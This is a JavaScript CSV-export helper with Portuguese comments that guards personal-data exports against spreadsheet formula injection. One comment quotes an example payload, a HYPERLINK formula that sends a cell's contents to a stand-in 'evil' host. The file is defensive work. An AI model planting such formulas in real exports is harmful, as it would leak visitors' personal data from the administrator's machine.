// Planilha CSV que não vira fórmula no Excel.

import { dataSecurityHeaders } from './security.js';

// CSV export helpers (shared by the consent / removal / metrics exports).
//
// INJEÇÃO DE FÓRMULA — o motivo de este arquivo não ser trivial. Campos como
// `consenter_name`, `user_agent`, `referrer` vêm crus do visitante. Excel/
// Sheets tratam uma célula começando com `=`,`+`,`-`,`@`,TAB,CR como fórmula e
// executam ao abrir — ex.: `=HYPERLINK("https://evil/?x="&A1,"clique")`. Aspas
// de CSV não bloqueiam isso (são citação, não escape de fórmula); a execução
// roda no computador do admin, com os dados pessoais abertos na tela.
//
// Defesa: prefixar com apóstrofo, que a planilha lê como "isto é texto".
const CSV_FORMULA_PREFIX = /^[-=+@\t\r]/;

/**
 * @param {unknown} v
 */
export function csvCell(v) {
  if (v === null || v === undefined) return '';
  let s = String(v);
  // Caracteres de controle fora, antes de tudo — não são dado legítimo e dão
  // para forjar a estrutura do arquivo.
  // eslint-disable-next-line no-control-regex
  s = s.replace(/[\x00-\x08\x0b\x0c\x0e-\x1f\x7f]/g, '');
  if (CSV_FORMULA_PREFIX.test(s)) s = "'" + s;
  return /[",\n\r]/.test(s) ? '"' + s.replace(/"/g, '""') + '"' : s;
}

/**
 * @param {string} filename
 * @param {string[]} cols
 * @param {Record<string, any>[]} rows
 */
export function csvResponse(filename, cols, rows) {
  const head = cols.map(csvCell).join(',');
  const lines = rows.map(r => cols.map(c => csvCell(r[c])).join(','));
  // Leading BOM so Excel opens UTF-8 (accents) correctly.
  const csv = '﻿' + [head, ...lines].join('\r\n') + '\r\n';
  return new Response(csv, {
    headers: {
      ...dataSecurityHeaders('text/csv; charset=utf-8'),
      // Nome vem de chamador interno, mas é interpolado num cabeçalho HTTP:
      // aspas e CR/LF fora, sempre, para que a origem do valor nunca precise
      // ser reauditada quando alguém acrescentar um export novo.
      'Content-Disposition': `attachment; filename="${String(filename).replace(/[^\w.-]/g, '_')}"`,
    },
  });
}
